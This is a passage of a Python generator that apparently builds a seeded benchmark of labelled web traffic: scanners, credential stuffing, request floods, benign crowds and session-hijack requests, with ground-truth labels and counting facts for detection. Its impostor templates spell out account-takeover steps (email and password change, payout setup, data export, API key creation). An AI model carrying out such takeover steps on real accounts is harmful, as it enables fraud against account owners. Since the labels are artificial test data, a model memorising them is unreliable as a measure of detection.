    return _parts("POST", "/api/email/preview", body=body, session=True, user_agent=r.choice((_browser(r), "python-requests/2.32.3")),
                  accept=_JSON, content_type=_JSON)


_CATAPULT = (_c_filename, _c_webshell, _c_parameter, _c_lookup, _c_template)


# --- impostor: a real session in someone else's hands ----------------------------


def _i_email(r):
    body = urlencode({"new_email": f"{r.choice(('acct', 'box', 'r.dalton'))}{r.randint(10, 99)}@example.net", "confirm": 1})
    return _parts("POST", "/account/email", body=body, user_agent=_browser(r), accept=_HTML, content_type=_FORM)


def _i_payout(r):
    body = json.dumps({"method": "bank_transfer", "account_holder": "R. Dalton", "reference": f"acct-demo-{r.randint(1000, 9999)}"})
    return _parts("POST", "/api/account/payout", body=body, user_agent="python-requests/2.32.3", accept=_JSON, content_type=_JSON)


def _i_export(r):
    return _parts("GET", "/account/orders/export", r.choice(("format=csv&range=all", "format=json&include=addresses")),
                  user_agent="curl/8.9.1", accept="*/*")


def _i_password(r):
    new = r.choice(("Zx81!harbour", "new-owner-2026", "qPw93-lamp"))
    body = urlencode({"new_password": new, "new_password_confirm": new, "sign_out_others": "on"})
    return _parts("POST", "/account/password", body=body, user_agent=_browser(r), accept=_HTML, content_type=_FORM)


def _i_api_key(r):
    body = json.dumps({"name": r.choice(("sync-backup", "reporting")), "scopes": ["orders:read", "customers:read"]})
    return _parts("POST", "/api/keys", body=body, user_agent="okhttp/4.12.0", accept=_JSON, content_type=_JSON)


def _i_checkout(r):
    body = urlencode({"shipping_name": "R. Dalton", "shipping_address": "Parcel locker 27, Dock Road 5", "shipping_method": "express",
                      "payment_method": "saved_card", "save_address": 0})
    return _parts("POST", "/checkout/confirm", body=body, user_agent=_browser(r), accept=_HTML, content_type=_FORM)


_IMPOSTOR = (_i_email, _i_payout, _i_export, _i_password, _i_api_key, _i_checkout)


# --- the stream ---------------------------------------------------------------


@dataclass
class _Req:
    """One request in the full stream. Only those with a `truth` become events."""

    ms: int
    seq: int
    source_ip: str
    failed_login: bool = False
    session: str | None = None
    wave: int = 0
    truth: str | None = None
    record: dict | None = None


class _Builder:
    def __init__(self, seed: int):
        self.r = random.Random(seed)
        self.stream: list[_Req] = []
        addresses = [f"{prefix}.{last}" for prefix in _GEO for last in range(1, 255)]
        self.r.shuffle(addresses)
        # People and attackers we follow get an address of their own; the two
        # crowds draw from separate pools so a shopper is never also a bot.
        self.named, self.shoppers, self.bots = addresses[:330], addresses[330:546], addresses[546:]
        self.monitor_ip = ""  # set by _background
        self._deck: list[Callable] = []
        self._cycles: dict[str, list] = {}

    def ip(self, not_country: str | None = None) -> str:
        for i, address in enumerate(self.named):
            if country_of(address) != not_country:
                return self.named.pop(i)
        raise RuntimeError("ran out of addresses")

    def session(self) -> str:
        return f"{self.r.getrandbits(64):016x}"

    def filler(self, t: float, ip: str, *, failed_login: bool = False, session: str | None = None) -> None:
        self.stream.append(_Req(round(t * 1000), len(self.stream), ip, failed_login, session))

    def judged(self, t: float, wave: int, truth: str, ip: str, parts: dict, *, session: str | None = None,
               failed_login: bool = False) -> None:
        if session is None and (parts["session"] is True or (parts["session"] is None and self.r.random() < 0.5)):
            session = self.session()
        headers = {"host": HOST, **parts["headers"]}
        if session is not None:
            headers["cookie"] = f"sid={session}"
        headers["x-geo-country"] = country_of(ip)
        record = {"method": parts["method"], "path": parts["path"], "query": parts["query"], "headers": headers,
                  "source_ip": ip, "body": parts["body"]}
        self.stream.append(_Req(round(t * 1000), len(self.stream), ip, failed_login, session, wave, truth, record))

    def plain(self) -> dict:
        if not self._deck:
            self._deck = [fn for fn, weight in _BENIGN_DECK for _ in range(weight)]
            self.r.shuffle(self._deck)
        return self._deck.pop()(self.r)

    def next_of(self, name: str, variants: tuple):
        """Deal the variants of one label in shuffled order, so all of them are used."""
        if not self._cycles.get(name):
            self._cycles[name] = list(variants)
            self.r.shuffle(self._cycles[name])
        return self._cycles[name].pop()


def _wave_start(wave: int) -> float:
    return (wave - 1) * (WAVE_SECONDS + WAVE_GAP_SECONDS)


def _spread(r: random.Random, requests: list[tuple], lo: float, hi: float, n: int) -> list[int]:
    """Pick n requests of a crowd to be judged: one from each of n equal slices
    of [lo, hi], each from a different source. `requests` holds (t, ip, ...)."""
    picked: list[int] = []
    width = (hi - lo) / n
    for k in range(n):
        seen = [requests[i][1] for i in picked]
        in_slice = [i for i, (t, ip, *_) in enumerate(requests)
                    if lo + k * width <= t < lo + (k + 1) * width and ip not in seen]
        picked.append(r.choice(in_slice))
    return picked


# --- episodes: an attacker (or crowd) and everything it sends ------------------


def _background(b: _Builder) -> None:
    """Regular visitors nobody judges, and the uptime check, across the whole round."""
    end = _wave_start(WAVES) + WAVE_SECONDS + 2
    regulars = [b.ip() for _ in range(40)]
    t = -12.0
    while t < end:
        b.filler(t, b.r.choice(regulars))
        t += b.r.expovariate(3.0)
    b.monitor_ip = b.ip()
    t = -12.0 + b.r.random()
    while t < end:
        b.filler(t, b.monitor_ip)
        t += 1.0


def _scouts(b: _Builder, wave: int, start: float, n: int) -> None:
    ua, probes = b.next_of("scouts", _SCANNERS)
    probes = list(probes)
    b.r.shuffle(probes)
    ip, t = b.ip(), start
    chosen = sorted(b.r.sample(range(4, len(probes)), n))
    for i, (method, path, query) in enumerate(probes):
        if i in chosen:
            b.judged(t, wave, "scouts", ip, _parts(method, path, query, session=False, user_agent=ua, accept="*/*"))
        else:
            b.filler(t, ip)
        t += b.r.uniform(0.35, 0.5)


def _knights(b: _Builder, wave: int, start: float, n: int) -> None:
    template = b.next_of("knights", _KNIGHTS)
    ip, t, target = b.ip(), start, _email(b.r)
    attempts = 12 + 4 * n
    guesses, accounts = b.r.sample(_GUESSES, attempts), b.r.sample(_ACCOUNTS, attempts)
    chosen = sorted(b.r.sample(range(12, attempts), n))
    for i in range(attempts):
        if i in chosen:
            b.judged(t, wave, "knights", ip, template(b.r, target, guesses[i], accounts[i]), failed_login=True)
        else:
            b.filler(t, ip, failed_login=True)
        t += b.r.uniform(0.25, 0.33)


def _ram(b: _Builder, wave: int, start: float, n: int) -> None:
    template = b.next_of("ram", _RAM)
    ip, t, rate = b.ip(), start, b.r.uniform(14, 20)
    total = int(rate * 6.2)
    # judged only once the count is established, then spread over the rest
    step = (total - 54) // n
    chosen = [54 + k * step + b.r.randrange(step) for k in range(n)]
    for i in range(total):
        if i in chosen:
            b.judged(t, wave, "ram", ip, template(b.r, i))
        else:
            b.filler(t, ip)
        t += b.r.uniform(0.8, 1.2) / rate


def _swarm(b: _Builder, wave: int, start: float, n: int) -> None:
    template = b.next_of("swarm", _SWARM)
    agents = b.r.sample(_BROWSERS + _TOOLS, 3)
    duration = 11.0
    requests = sorted((start + b.r.uniform(0, duration), ip)
                      for ip in b.r.sample(b.bots, b.r.randint(170, 200))
                      for _ in range(b.r.choice((1, 2, 2, 3, 4))))
    chosen = _spread(b.r, requests, start + 5, start + duration - 0.2, n)  # judged once the flood is up
    for i, (t, ip) in enumerate(requests):
        if i in chosen:
            b.judged(t, wave, "swarm", ip, template(b.r, b.r.choice(agents)))
        else:
            b.filler(t, ip)


def _festival(b: _Builder, wave: int, start: float, n: int) -> None:
    campaign = b.next_of("festival", _CAMPAIGNS)
    duration = WAVE_SECONDS - 1.0
    requests = []
    for ip in b.r.sample(b.shoppers, b.r.randint(130, 160)):
        session, t = b.session(), start + b.r.uniform(0, duration - 4)
        for _ in range(b.r.randint(3, 6)):
            if t < start + duration:
                requests.append((t, ip, session))
            t += b.r.uniform(0.8, 2.8)
    requests.sort()
    chosen = _spread(b.r, requests, start + 5, start + duration, n)  # judged once the crowd has gathered
    shapes = list(_FESTIVAL)
    b.r.shuffle(shapes)
    for i, (t, ip, session) in enumerate(requests):
        if i in chosen:
            b.judged(t, wave, "festival", ip, shapes[chosen.index(i) % len(shapes)](b.r, campaign), session=session)
        else:
            b.filler(t, ip, session=session)


# --- single visitors: placed at a time handed in by the wave --------------------


def _lone_attack(b: _Builder, wave: int, truth: str, variants: tuple) -> Callable[[float], None]:
    def place(t: float) -> None:
        ip = b.ip()
        # some attackers arrive cold, some have been poking around for a few seconds
        for _ in range(b.r.choice((0, 0, 1, 3, 7, 14))):
            b.filler(t - b.r.uniform(0.2, 6.0), ip)
        b.judged(t, wave, truth, ip, b.next_of(truth, variants)(b.r))

    return place


def _impostor(b: _Builder, wave: int) -> Callable[[float], None]:
    def place(t: float) -> None:
        owner = b.ip()
        thief = b.ip(not_country=country_of(owner))
        session = b.session()
        for _ in range(b.r.randint(1, 4)):  # the owner, earlier, from home
            b.filler(t - b.r.uniform(30, 240), owner, session=session)
        for _ in range(b.r.choice((0, 1, 2, 3))):
            b.filler(t - b.r.uniform(0.3, 5.0), thief, session=session)
        b.judged(t, wave, "impostor", thief, b.next_of("impostor", _IMPOSTOR)(b.r), session=session)

    return place


def _visitor(b: _Builder, wave: int) -> Callable[[float], None]:
    return lambda t: b.judged(t, wave, "benign", b.ip(), b.plain())


def _retrying_login(b: _Builder, wave: int) -> Callable[[float], None]:
    def place(t: float) -> None:
        ip = b.ip()
        for _ in range(b.r.choice((1, 1, 2, 3))):  # mistyped it first
            b.filler(t - b.r.uniform(3, 25), ip, failed_login=True)
        b.judged(t, wave, "benign", ip, _b_login(b.r))

    return place


def _roaming(b: _Builder, wave: int) -> Callable[[float], None]:
    def place(t: float) -> None:
        home = b.ip()
        away = b.ip(not_country=country_of(home))
        session = b.session()
        for _ in range(b.r.randint(1, 3)):
            b.filler(t - b.r.uniform(25, 80), home, session=session)
        b.judged(t, wave, "benign", away, b.r.choice(_ROAMING)(b.r), session=session)

    return place


def _uptime_check(b: _Builder, wave: int) -> Callable[[float], None]:
    return lambda t: b.judged(t, wave, "benign", b.monitor_ip, _b_health(b.r))


def _office(b: _Builder, wave: int, people: int) -> list[Callable[[float], None]]:
    """Many colleagues behind one address: busy, but each request is ordinary."""
    ip, start = b.ip(), _wave_start(wave)
    t = start - 10
    while t < start + WAVE_SECONDS:
        b.filler(t, ip)
        t += b.r.uniform(0.25, 0.42)
    return [lambda t: b.judged(t, wave, "benign", ip, b.plain()) for _ in range(people)]


# --- the round -----------------------------------------------------------------

# Per wave: the attack kinds it features with their judged events (a tuple means
# several separate attackers), the festival events, and the wave's size.
_PLAN = {
    1: ({"scouts": (3, 2), "knights": (3, 2), "archers": 4}, 0, 40),
    2: ({"ladder_crew": 5, "impostor": 5, "catapult": 4}, 6, 40),
    3: ({"ram": (3, 3, 3), "scouts": (2, 2), "archers": 5}, 0, 40),
    4: ({"swarm": 4, "knights": (2, 2), "catapult": 5}, 0, 40),
    5: ({"swarm": 5, "ladder_crew": 4, "impostor": 4}, 6, 40),
}
_LONE = {"ladder_crew": _LADDER, "archers": _ARCHERS, "catapult": _CATAPULT}


def _wave(b: _Builder, wave: int) -> None:
    attacks, festival, size = _PLAN[wave]
    start = _wave_start(wave)
    single: list[Callable[[float], None]] = []
    judged = festival

    if festival:
        _festival(b, wave, start + 0.4, festival)
    for kind, count in attacks.items():
        judged += sum(count) if isinstance(count, tuple) else count
        if kind == "scouts":
            _scouts(b, wave, start + b.r.uniform(0.3, 2.5), count[0])
            _scouts(b, wave, start + b.r.uniform(10, 12), count[1])
        elif kind == "knights":
            _knights(b, wave, start + b.r.uniform(0.3, 2), count[0])
            _knights(b, wave, start + b.r.uniform(9, 11), count[1])
        elif kind == "ram":
            for k, n in enumerate(count):
                _ram(b, wave, start + 0.4 + 6.4 * k, n)
        elif kind == "swarm":
            # in the last wave the swarm arrives while the sale crowd is at the gate
            _swarm(b, wave, start + (7.5 if festival else 3.0), count)
        elif kind == "impostor":
            single += [_impostor(b, wave) for _ in range(count)]
        else:
            single += [_lone_attack(b, wave, kind, _LONE[kind]) for _ in range(count)]

    benign = size - judged
    single += _office(b, wave, 2)
    single += [_retrying_login(b, wave) for _ in range(2)]
    single += [_roaming(b, wave), _uptime_check(b, wave)]
    single += [_visitor(b, wave) for _ in range(benign - 6)]

    # even pacing: one single visitor per slice of the wave, in shuffled order
    b.r.shuffle(single)
    width = (WAVE_SECONDS - 0.6) / len(single)
    for k, place in enumerate(single):
        place(start + 0.3 + (k + b.r.uniform(0.1, 0.9)) * width)


def _count_facts(stream: list[_Req], i: int, times: list[int], first_country: dict[str, str]) -> dict:
    q = stream[i]
    window = stream[bisect_right(times, q.ms - 10_000, 0, i + 1): i + 1]
    earlier = stream[bisect_right(times, q.ms - 60_000, 0, i): i]
    sources = []
    for other in window:
        if other.source_ip not in sources:
            sources.append(other.source_ip)
    return {
        "requests_from_source_10s": sum(1 for other in window if other.source_ip == q.source_ip),
        "failed_logins_60s": sum(1 for other in earlier if other.failed_login and other.source_ip == q.source_ip),
        "session_origin_changed": q.session is not None and first_country[q.session] != country_of(q.source_ip),
        "site_requests_10s": len(window),
        "distinct_sources_10s": len(sources),
    }


def build_scenario(seed: int) -> list[Event]:
    """The same seed always gives the same scenario."""
    b = _Builder(seed)
    _background(b)
    for wave in range(1, WAVES + 1):
        _wave(b, wave)

    stream = sorted(b.stream, key=lambda q: (q.ms, q.seq))
    times = [q.ms for q in stream]
    first_country: dict[str, str] = {}
    for q in stream:
        if q.session is not None:
            first_country.setdefault(q.session, country_of(q.source_ip))

    events = []
    for i, q in enumerate(stream):
        if q.truth is None:
            continue
        events.append(Event(
            id=f"e{len(events) + 1:04d}",
            wave=q.wave,
            t=q.ms / 1000,
            truth=q.truth,
            record=q.record,
            facts=_count_facts(stream, i, times, first_country),
        ))
    return events


def main(argv: list[str] | None = None) -> None:
    parser = argparse.ArgumentParser(description="Write the siege scenario as JSON lines.")
    parser.add_argument("--seed", type=int, default=1)
    parser.add_argument("--out", required=True)
    args = parser.parse_args(argv)
    events = build_scenario(args.seed)
    save_scenario(events, args.out)
    counts = Counter(event.truth for event in events)
    print(f"{len(events)} events, {events[-1].wave} waves, {events[-1].t:.1f} s -> {args.out}")
    print(", ".join(f"{label} {counts[label]}" for label in ALL_LABELS))


if __name__ == "__main__":
    main()
